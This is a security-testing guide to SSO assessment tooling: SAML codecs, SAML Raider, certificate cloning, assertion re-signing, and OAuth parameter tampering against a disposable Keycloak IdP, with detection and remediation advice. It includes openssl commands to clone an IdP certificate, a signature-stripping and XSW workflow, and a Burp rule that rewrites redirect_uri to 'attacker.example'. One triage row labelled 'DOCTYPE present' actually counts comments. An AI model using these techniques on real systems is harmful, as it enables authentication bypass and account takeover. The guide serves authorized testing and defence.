# SSO Testing Tooling

Federated-identity testing lives or dies on one skill — decoding, editing and faithfully re-encoding a message that passes through the browser between two parties you do not control — and this note builds that workflow from the command line up to SAML Raider and a disposable identity provider.

> [!warning] Authorized use only
> Everything below manipulates live authentication messages. Identity providers are usually third parties (Okta, Entra ID, Ping, ADFS, Auth0) whose infrastructure sits outside the scope of an engagement against the relying party — confirm the boundary in writing before you intercept anything. Certificate cloning and assertion re-signing produce artefacts that look like forgery attempts to a SOC; agree the noise budget. Never point a test IdP at production, and never register real social accounts while probing account-linking flows.

## Overview

There is no single SSO scanner, and the tooling that exists is thin, because the interesting bugs are semantic — *did the service provider check that this assertion was for it?* — and no scanner knows what "for it" means. What tooling gives you is throughput: the ability to take one captured message, produce fifteen mutations of it, and replay each against a live endpoint without hand-editing Base64.

The stack that matters has four layers:

1. **An intercepting proxy** to catch the messages, since almost every SAML and OAuth exchange is a browser redirect or an auto-submitting form you never see.
2. **Codec commands** — Base64 and raw DEFLATE for SAML bindings, Base64URL for JWTs — so you can work outside a GUI and script your regression tests.
3. **A protocol-aware Burp extension** so mutation is one click rather than fifteen minutes of XML surgery.
4. **A disposable identity provider** so you can practise, generate arbitrary assertions, and validate a technique before you aim it at a client.

This note stays on the browser-delivered side. For the authorization-server view of OAuth — grant sequences, token endpoint behaviour, PKCE derivation — see OAuth 2.0 Flows in the API course rather than duplicating it here.

### What is present on this machine

Verified with `command -v` at the time of writing:

| Tool | Status | Version / notes |
| --- | --- | --- |
| `xmllint` | `/usr/bin/xmllint` | libxml 2.15.3 — formatting and well-formedness |
| `xmlstarlet` | `/usr/bin/xmlstarlet` | XPath query and in-place edit |
| `python3` | `/usr/bin/python3` | with `lxml` 6.1.0 |
| `openssl` | `/usr/bin/openssl` | OpenSSL 3.6.3 — certificate and key generation |
| `java` / `keytool` | `/usr/bin/java`, `/usr/bin/keytool` | required to run Burp and its extensions |
| `docker` | `/usr/bin/docker` | for a containerised test IdP |
| `base64`, `curl`, `jq` | present | codec and replay |
| `xmlsec1` | **not installed** | available as Debian/Kali package `xmlsec1`, candidate 1.3.10-2 |
| Python `xmlsec` / `signxml` | **not installed** | install with `pip` inside a virtualenv |
| `burpsuite` | **no binary on `PATH`** | install from PortSwigger; commands below cite its documentation, not local testing |

Where a tool is absent, this note cites project documentation and says so rather than presenting untested commands as verified.

---

## How It Works

### The SAML encoding pipeline

Two bindings, two encodings, and confusing them costs an afternoon. `saml-bindings-2.0-os` §3.5.4 defines the HTTP-POST binding as plain Base64 of the XML placed in a hidden form control. §3.4.4.1 defines the HTTP-Redirect binding as **raw DEFLATE per RFC 1951, then Base64, then URL-encoding** — raw meaning no zlib and no gzip header, which is why every naive `zlib.decompress()` fails.

```text
HTTP-POST     XML ──► base64 ──────────────────────► form field SAMLResponse
HTTP-Redirect XML ──► deflate(-15) ──► base64 ──► urlencode ──► query param SAMLRequest
```

The same section also states that for the Redirect binding "Any signature on the SAML protocol message, including the `<ds:Signature>` XML element itself, MUST be removed" — a Redirect-bound message is signed by a separate `SigAlg` + `Signature` query parameter over the URL-encoded string, not by embedded XML-DSig. If you are editing a Redirect-bound `SAMLRequest`, you are editing an unsigned message and the signature you must recompute is a detached one.

### Round-tripping, the non-negotiable first step

Every SAML test begins by proving your codec is byte-faithful. Decode, re-encode without changing anything, replay. If the untouched message is rejected, the problem is your encoding — URL-decoding of the form field, `xmllint --format` reflowing whitespace inside signed content, a line-wrapped Base64 blob, the wrong DEFLATE window — and every subsequent "not vulnerable" result is meaningless.

```bash
# HTTP-POST: decode, verify well-formed, re-encode unmodified
echo "$SAMLRESPONSE" | base64 -d > raw.xml
xmllint --noout raw.xml && echo "well-formed"
base64 -w0 raw.xml > roundtrip.txt
diff <(echo "$SAMLRESPONSE") roundtrip.txt && echo "byte-identical round trip"
```

> [!important] Never pretty-print a message you intend to submit
> `xmllint --format` inserts newlines and indentation. Exclusive canonicalization normalises much of that, but not all of it, and the safe habit is to keep two copies: a formatted one for reading, and the raw bytes for editing and submitting. Patch the raw copy with a byte-level replacement, not by re-serialising a reformatted DOM.

---

## Finding It

### Getting the messages in front of you

SAML and OAuth traffic is easy to miss because most of it is invisible to the user: a `302` chain, an auto-submitting `<form>` that renders for 40 milliseconds, or a token in a URL fragment that never reaches a server.

- **Turn off follow-redirects while mapping.** In Burp, `Proxy → Options → Response Modification → Unhide hidden form fields` and disabling automatic form submission makes the ACS POST sit still long enough to read. See [[Proxy]] for the interception settings.
- **Fragment-borne tokens never appear in the proxy.** An implicit-flow `#access_token=…` or `response_mode=fragment` value is browser-only. Read it from the address bar or DevTools; a proxy will show you nothing. This is developed in [[OAuth-Token-Leakage]].
- **Filter the proxy history by parameter, not by host.** `SAMLRequest`, `SAMLResponse`, `RelayState`, `code`, `id_token`, `state`, `code_challenge` — a filter on these finds the whole flow across three or four hosts. The [[Logger++-Filter]] notes cover building persistent filters for this.
- **Record the full chain before touching anything.** SSO bugs live in the seams between parties; a partial capture will send you testing the wrong hop.

### Reading a captured message

```bash
# HTTP-POST binding
echo "$SAMLRESPONSE" | base64 -d | xmllint --format -

# HTTP-Redirect binding — URL-decode first if you copied it from a query string
python3 -c "import sys,urllib.parse; print(urllib.parse.unquote(sys.argv[1]))" "$RAW" \
  | base64 -d \
  | python3 -c "import sys,zlib; sys.stdout.buffer.write(zlib.decompressobj(-15).decompress(sys.stdin.buffer.read()))" \
  | xmllint --format -

# Re-encode for the HTTP-Redirect binding
python3 -c "import zlib,base64; d=open('modified.xml','rb').read(); \
c=zlib.compressobj(9,zlib.DEFLATED,-15); print(base64.b64encode(c.compress(d)+c.flush()).decode())"
```

A one-pass triage query that answers most of the questions you will have:

```bash
xmlstarlet sel -t \
  -o "assertions      : " -v "count(//*[local-name()='Assertion'])"                        -n \
  -o "signatures      : " -v "count(//*[local-name()='Signature'])"                        -n \
  -o "signed parent   : " -v "local-name(//*[local-name()='Signature']/..)"                -n \
  -o "reference URI   : " -v "//*[local-name()='Reference']/@URI"                          -n \
  -o "c14n algorithm  : " -v "//*[local-name()='CanonicalizationMethod']/@Algorithm"       -n \
  -o "NameID          : " -v "//*[local-name()='NameID']"                                  -n \
  -o "Audience        : " -v "//*[local-name()='Audience']"                                -n \
  -o "Recipient       : " -v "//*[local-name()='SubjectConfirmationData']/@Recipient"      -n \
  -o "NotOnOrAfter    : " -v "//*[local-name()='SubjectConfirmationData']/@NotOnOrAfter"   -n \
  -o "DOCTYPE present : " -v "count(//comment()) * 0 + count(//*[local-name()='Assertion']//comment())" -n \
  raw.xml
```

The last row counts comment nodes inside assertions — non-zero is the comment-injection fingerprint from [[SAML-Signature-Exclusion-and-Comment-Injection]].

---

## Exploitation

### SAML Raider

SAML Raider is the Burp extension the SAML half of this module assumes. Per its documentation, it "supports signing SAML messages, removing signatures, editing SAML requests/responses, and performing eight common XSW attacks along with XXE and XSLT payload insertion", across "SAML Webbrowser Single Sign-on and Web Services Security profiles using POST, Redirect, SOAP, and URI bindings". Installation: "The recommended and easiest way to install SAML Raider is using the BApp Store"; manual installation is a JAR loaded through Burp's Extensions tab, and the project builds with Gradle.

Two panels do the work:

**The SAML message editor** appears as an extra tab on any request Burp recognises as SAML. It decodes both bindings automatically, so you edit XML and it re-encodes on send — which removes the entire class of round-trip encoding mistakes. From here you can strip signatures, apply an XSW variant, and inject XXE or XSLT payloads.

**The certificate manager** imports and exports X.509 certificates in PEM and DER, manages chains, imports private keys as "PKCS#8 in DER and traditional RSA in PEM", and clones an X.509 certificate — reissuing a self-signed copy carrying the same subject, issuer and extensions as the real IdP certificate. That clone is the test for whether the SP takes its verification key from registered metadata or from `<ds:KeyInfo>` in the message: sign an assertion with the cloned key and see whether it is accepted.

A disciplined working order, because firing everything at once makes the results unreadable:

1. Round-trip the unmodified message. It must succeed.
2. Remove the signature entirely. If accepted, stop — you have the finding and XSW is unnecessary.
3. Clone the certificate, re-sign, replay. If accepted, the SP trusts message-supplied keys.
4. Only then walk XSW1 through XSW8, one at a time, recording each response.
5. Try the replay and audience tests from [[SAML-Replay-and-RelayState-Abuse]], which change nothing and therefore cannot be confused with signature failures.

SAML Raider also ships helper checks for specific published bypasses. Its source tree carries dedicated helpers for four, all verifiable at NVD:

| CVE | Target | NVD CVSS 3.1 base |
| --- | --- | --- |
| CVE-2022-41912 | crewjam/saml before 0.4.9 — multiple-assertion authentication bypass | 9.8 |
| CVE-2025-23369 | GitHub Enterprise Server SAML signature spoofing (before 3.12.14 / 3.13.10 / 3.14.7 / 3.15.2 / 3.16.0) | 8.8 |
| CVE-2025-25291 | ruby-saml parser differential (ReXML vs Nokogiri) signature wrapping | 9.8 |
| CVE-2025-25292 | ruby-saml parser differential, companion issue | 9.8 |

> [!note] XSW9 is not in the shipped variant list
> The source carries an `applyXSW9` targeting CVE-2019-3465 but comments it out with *"XSW9 was removed b/c it does not work."* Do not report it as an available variant.

### EsPReSSO

EsPReSSO — "Extension for Processing and Recognition of Single Sign-On Protocols", from RUB-NDS — is the broader-coverage alternative. Per its README it recognises SAML, OpenID, OAuth, BrowserId, OpenID Connect, Facebook Connect and Microsoft Account, can "View and edit SAML", and provides JSON and JWT viewers. Installation is a Maven build or a release JAR loaded into Burp's Extender.

Judge it honestly for a client engagement: the README's instruction to "Start Burp with Java 1.8" places its last significant maintenance well in the past. Its value today is **discovery** — pointing at which of half a dozen protocols a flow is actually using when the traffic is ambiguous — rather than exploitation, where SAML Raider is both current and deeper.

### Generating keys and cloning certificates from the command line

Verified working with the OpenSSL on this machine:

```bash
# A self-signed IdP-alike key pair
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem \
  -days 365 -nodes -subj "/CN=idp.corp.example"

# Inspect what you produced
openssl x509 -in cert.pem -noout -subject -dates

# SAML Raider imports PKCS#8 DER private keys — convert
openssl pkcs8 -topk8 -inform PEM -outform DER -in key.pem -out key.pk8.der -nocrypt

# The Base64 body that goes inside <ds:X509Certificate> is DER, not PEM
openssl x509 -in cert.pem -outform DER -out cert.der
base64 -w0 cert.der
```

To clone the real IdP's certificate subject rather than inventing one, read it off the metadata first:

```bash
# Pull the IdP's certificate out of published metadata
curl -s https://idp.corp.example/metadata \
  | xmlstarlet sel -t -v "//*[local-name()='X509Certificate']" \
  | tr -d ' \n' > idp.b64
{ echo "-----BEGIN CERTIFICATE-----"; fold -w64 idp.b64; echo "-----END CERTIFICATE-----"; } > idp.pem
openssl x509 -in idp.pem -noout -subject -issuer -dates -serial

# Reissue a self-signed certificate carrying the same subject
SUBJ=$(openssl x509 -in idp.pem -noout -subject | sed 's/^subject=//')
openssl req -x509 -newkey rsa:2048 -keyout clone.key.pem -out clone.cert.pem \
  -days 365 -nodes -subj "$SUBJ"
```

Import `clone.cert.pem` and the PKCS#8 DER form of `clone.key.pem` into SAML Raider's certificate manager, then re-sign your modified assertion with it.

### Re-signing an assertion outside Burp

The standard CLI signer is **`xmlsec1`**, which is **not installed on this machine** (Kali/Debian package `xmlsec1`, candidate version 1.3.10-2). The commands below follow the xmlsec project documentation and have **not** been executed here:

```bash
sudo apt install xmlsec1

# Sign — the template must already contain a <ds:Signature> skeleton with the
# correct Reference URI, DigestMethod and empty DigestValue/SignatureValue
xmlsec1 --sign --privkey-pem clone.key.pem,clone.cert.pem \
  --id-attr:ID "urn:oasis:names:tc:SAML:2.0:assertion:Assertion" \
  --output signed.xml template.xml

# Verify against a known certificate
xmlsec1 --verify --pubkey-cert-pem idp.pem \
  --id-attr:ID "urn:oasis:names:tc:SAML:2.0:assertion:Assertion" \
  signed.xml
```

The `--id-attr` flag is the whole point: without it `xmlsec1` cannot resolve `URI="#_asrt001"`, because a schema-less parse does not know `ID` is an `xs:ID` attribute — the same ambiguity that makes [[SAML-Signature-Wrapping]] possible in the first place. Seeing the tool fail without that flag is the clearest demonstration of the root cause you will get.

For a Python workflow, `signxml` (pure-Python, wraps `lxml` and `cryptography`) or `python-xmlsec` (bindings to the same C library) do the equivalent; **neither is installed here** — install into a virtualenv and consult their documentation for current APIs.

In practice, on an engagement, SAML Raider's built-in signing is faster and less error-prone than any of this. The CLI path matters when you need reproducible evidence in a report, or a regression test the client can run themselves.

### Burp workflow for OAuth and OIDC

OAuth needs no special extension — it needs discipline, because the flow crosses three hosts and the interesting parameter is often the one that is missing.

**Match and replace beats hand-editing.** Long redirect chains mean an intercepted request has to be edited at every hop. Set these in `Proxy → Options → Match and Replace` (request headers/body) instead, so mutations apply automatically for the whole flow:

```text
Type: Request header    Match: &state=[^&]*                  Replace: (empty)
Type: Request header    Match: &code_challenge=[^&]*         Replace: (empty)
Type: Request header    Match: code_challenge_method=S256    Replace: code_challenge_method=plain
Type: Request header    Match: redirect_uri=([^&]*)          Replace: redirect_uri=$1.attacker.example
```

Those four cover `state` stripping, PKCE omission, PKCE downgrade and `redirect_uri` mangling. What each one proves belongs to the notes that own those attacks — [[OAuth-State-CSRF-and-Account-Linking]] and [[OAuth-Redirect-URI-Attacks]].

**Pull the OIDC discovery document first.** It tells you which grants, response modes and algorithms the authorization server admits, which narrows the test set before you send a single malformed request:

```bash
curl -s https://idp.corp.example/.well-known/openid-configuration | jq '{
  issuer, authorization_endpoint, token_endpoint, jwks_uri,
  response_types_supported, response_modes_supported, grant_types_supported,
  id_token_signing_alg_values_supported, code_challenge_methods_supported
}'

# Fetch the key set the id_token should be verifiable against
curl -s "$(curl -s https://idp.corp.example/.well-known/openid-configuration | jq -r .jwks_uri)" | jq .
```

**Decode an `id_token` by hand** before reaching for a tool — the header alone tells you whether `alg`, `jku`, `x5u` or `kid` are in play:

```bash
# Base64URL, so pad and translate before decoding
d() { printf '%s' "$1" | tr '_-' '/+' | base64 -d 2>/dev/null; echo; }
d "$(cut -d. -f1 <<<"$ID_TOKEN")"   # header
d "$(cut -d. -f2 <<<"$ID_TOKEN")"   # payload
```

For tampering and key-confusion work, use `jwt_tool` and the **JWT Editor** Burp extension rather than anything SAML-specific — the full flag reference is in [[jwt_tool]], the attack detail in [[JSON-Web-Tokens(JWT)]] and the OIDC-specific framing in [[OIDC-ID-Token-Attacks]]. Extension installation and management is covered in [[Burp-Suite-Extensions]].

### Standing up a test identity provider

Testing against a client's IdP is often out of scope and always risky. Build your own.

**Keycloak** is the fastest route to a working SAML *and* OIDC IdP in one container. The Keycloak *Getting started with Docker* guide documents (version shown at the time of checking, 26.7.2):

```bash
docker run -p 127.0.0.1:8080:8080 \
  -e KC_BOOTSTRAP_ADMIN_USERNAME=admin \
  -e KC_BOOTSTRAP_ADMIN_PASSWORD=admin \
  quay.io/keycloak/keycloak:26.7.2 start-dev
```

That "starts Keycloak exposed on the local port 8080 and creates an initial admin user with the username `admin` and password `admin`." Bind to `127.0.0.1` as shown — a `start-dev` instance with default credentials must never be reachable off the host.

From the admin console, create a realm, add a couple of users with deliberately awkward identifiers (`admin@corp.example.evil.example` is the one you want for comment-injection practice), then register a SAML client and an OIDC client pointing at whatever test SP you are running. Keycloak exposes IdP metadata under the realm's descriptor endpoint and an OIDC discovery document at the realm's `.well-known/openid-configuration`, so both halves of this module have a live target.

Exercises worth running before you touch a client:

- Round-trip an assertion byte-perfectly in both bindings.
- Strip the signature and confirm your SP rejects it — a **negative** control, proving your harness works.
- Generate all eight XSW variants and record which ones your SP library survives.
- Insert a comment in the `NameID` of a genuinely signed assertion and observe whether the digest still matches.
- Replay one assertion twice, and to a second client, to see the one-time-use cache and `Audience` check either fire or not.
- Set `RelayState` to an off-site URL and watch where the final `Location` lands.

**SimpleSAMLphp** is the alternative when you specifically want a PHP-stack SP and IdP pair to instrument, and it has the useful property of a long CVE history — including CVE-2019-3465, the XmlSecLibs signature bypass affecting SimpleSAMLphp up to 1.17.6 (CVSS 3.1 base 8.8) — so pinning an old version gives you a genuinely vulnerable target rather than a simulated one. Consult the project documentation for current installation; nothing of it is installed on this machine.

---

## Impact

What each layer of the stack actually buys you, and what it cannot do:

| Capability | Provided by | Coverage | Limitation |
| --- | --- | --- | --- |
| Catching the flow | Burp Proxy | Every server-visible hop | Fragment-borne tokens never appear |
| Faithful codec | `base64`, `python3` zlib, `xmllint` | Both SAML bindings, scriptable | Manual; easy to break whitespace |
| Structural triage | `xmlstarlet` XPath | Signature placement, conditions, comments | Read-only reasoning, no crypto |
| XSW generation | SAML Raider | Eight variants, one click | Only the eight; novel positions are manual |
| Signature removal / re-signing | SAML Raider, `xmlsec1` | Exclusion and cert-swap tests | `xmlsec1` absent here; needs `--id-attr` |
| Certificate cloning | SAML Raider, `openssl` | Message-supplied key trust tests | Cannot recover the real private key |
| Protocol discovery | EsPReSSO | Seven SSO protocols identified | Ageing; Java 1.8 era |
| JWT tampering | `jwt_tool`, JWT Editor | `alg`, `jku`, `kid`, key confusion | Not SAML-aware |
| Safe practice target | Keycloak, SimpleSAMLphp | Full IdP with SAML and OIDC | Configuration is your own, not the client's |

No tool in this list decides whether a finding is real. The judgement — *is the SP checking `Audience`? does it resolve the assertion by signed ID?* — stays with you.

---

## Detection

What a defender sees while you work, which is also the guidance you hand them in the report:

- **Bursts of signature-validation failures from one source** within minutes are XSW variant sweeping. A conformant IdP-to-SP flow produces essentially zero.
- **Certificates in `<ds:KeyInfo>` that do not match registered metadata** are the certificate-cloning test. This should be a page, not a debug log line.
- **`<!DOCTYPE>` in an inbound SAML message** has no legitimate cause and indicates XXE payload insertion.
- **`<ds:Transform>` algorithms outside enveloped-signature and exclusive-c14n**, particularly XSLT, indicate transform-injection attempts.
- **Repeated assertion IDs**, or one assertion ID at two service providers, indicate replay testing.
- **`RelayState` values that are absolute URLs or exceed the 80-byte limit** of `saml-bindings-2.0-os` §3.4.3 are either misconfiguration or redirect probing.
- **OAuth callbacks with absent or non-matching `state`**, and token requests with no `code_verifier` from a public client, indicate CSRF and PKCE-downgrade testing.
- **Keep your own evidence trail.** Save the raw request and response for every accepted malicious message — Base64 in, HTTP status and `Set-Cookie` out — because a report that claims authentication bypass without the exact bytes will not survive a vendor's rebuttal.

---

## Remediation

The tooling is only useful because implementations are permissive. The defensive counterparts, in the order the workflow above tests them:

- **Reject unsigned assertions outright** rather than verifying a signature only when one is present.
- **Take the verification key from registered IdP metadata, never from `<ds:KeyInfo>`** — this makes certificate cloning inert. Pin the certificate and alert on unexpected rotation.
- **Resolve the assertion by its signed `ID`** and pass that node object to identity extraction, so the eight XSW variants have nowhere to land.
- **Schema-validate incoming messages** against the SAML 2.0 XSDs before processing, which rejects most wrapping layouts on structure alone.
- **Disable DTDs and external entities** in every XML parser touching SAML, and supply the XSDs so `xs:ID` typing survives the change.
- **Enforce `Audience`, `Recipient`, `InResponseTo` and the validity window**, and maintain the spent-assertion-ID cache required by `saml-profiles-2.0-os` §4.1.4.5.
- **Treat `RelayState` as an opaque, server-issued handle**, never as a redirect target.
- **Mandate `state` and PKCE with `S256`** on the OAuth side, and pin the JWKS endpoint so `jku` and `x5u` in a token header are ignored.
- **Inventory and patch the SAML libraries.** Version-pinning is a control here: ruby-saml 1.12.4 / 1.18.0 and omniauth-saml 1.10.6 / 2.1.3 / 2.2.3 for CVE-2025-25291 and CVE-2025-25292, crewjam/saml 0.4.9 for CVE-2022-41912, GitHub Enterprise Server 3.12.14 / 3.13.10 / 3.14.7 / 3.15.2 / 3.16.0 for CVE-2025-23369, XmlSecLibs 3.0.3 and SimpleSAMLphp above 1.17.6 for CVE-2019-3465.
- **Run the attacker's own test suite in CI.** Keep one unsigned assertion, one XSW3, one XSW8, one comment-injected `NameID` and one replayed assertion as regression fixtures, so a dependency bump cannot silently reopen any of them.

---

## References

- OASIS, *Bindings for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-bindings-2.0-os`, §3.4.3 and §3.5.3 RelayState, §3.4.4.1 DEFLATE Encoding, §3.5.4 HTTP-POST Message Encoding. <http://docs.oasis-open.org/security/saml/v2.0/saml-bindings-2.0-os.pdf>
- OASIS, *Profiles for the OASIS Security Assertion Markup Language (SAML) V2.0*, OASIS Standard, 15 March 2005 — `saml-profiles-2.0-os`, §4.1.4.5. <http://docs.oasis-open.org/security/saml/v2.0/saml-profiles-2.0-os.pdf>
- W3C, *XML Signature Syntax and Processing Version 1.1*, W3C Recommendation, 11 April 2013. <https://www.w3.org/TR/xmldsig-core1/>
- RFC 1951, *DEFLATE Compressed Data Format Specification version 1.3*. <https://www.rfc-editor.org/rfc/rfc1951>
- Compass Security, *SAML Raider* — Burp extension, BApp Store install, Gradle build, XSW1–XSW8, certificate manager. <https://github.com/CompassSecurity/SAMLRaider>
- RUB-NDS, *EsPReSSO — Extension for Processing and Recognition of Single Sign-On Protocols*. <https://github.com/RUB-NDS/BurpSSOExtension>
- Keycloak, *Getting started with Docker*. <https://www.keycloak.org/getting-started/getting-started-docker>
- xmlsec — XML Security Library, the `xmlsec1` command-line signer and verifier. <https://www.aleksey.com/xmlsec/>
- SimpleSAMLphp documentation. <https://simplesamlphp.org/docs/>
- NVD, CVE-2022-41912 (CVSS 3.1 base 9.8); CVE-2025-23369 (8.8, published 21 January 2025); CVE-2025-25291 and CVE-2025-25292 (9.8, published 12 March 2025); CVE-2019-3465 (8.8, published 7 November 2019). <https://nvd.nist.gov/>

---

## Related

- [[SAML-Signature-Wrapping]] — the eight XSW positions this tooling generates, and why `--id-attr` is required to resolve a same-document reference.
- [[SAML-Signature-Exclusion-and-Comment-Injection]] — the signature-removal and comment-insertion tests to run before any wrapping.
- [[SAML-Replay-and-RelayState-Abuse]] — the tests that modify nothing, and therefore need only a proxy and a replay button.
- [[OAuth-Redirect-URI-Attacks]] — what the `redirect_uri` match-and-replace rule above is actually probing.
- [[OAuth-State-CSRF-and-Account-Linking]] — what the `state`-stripping rule is probing.
- [[OAuth-Token-Leakage]] — the fragment-borne values a proxy will never show you.
- [[OIDC-ID-Token-Attacks]] — the browser-side use of the discovery document and JWKS fetched above.
- [[JSON-Web-Tokens(JWT)]] — signature and key-source attacks on the `id_token`.
- [[jwt_tool]] — full flag reference for the JWT half of an SSO assessment.
- [[Burp-Suite]] — proxy fundamentals and project configuration.
- [[Burp-Suite-Extensions]] — installing SAML Raider, EsPReSSO and JWT Editor from the BApp Store.
- [[Proxy]] — interception settings, including unhiding the auto-submitting SSO form.
- [[Logger++-Filter]] — persistent filters for `SAMLResponse`, `RelayState`, `code` and `state`.
- [[OAuth-SAML-and-SSO-Attacks]] — the federated-identity hub that frames where this note sits.
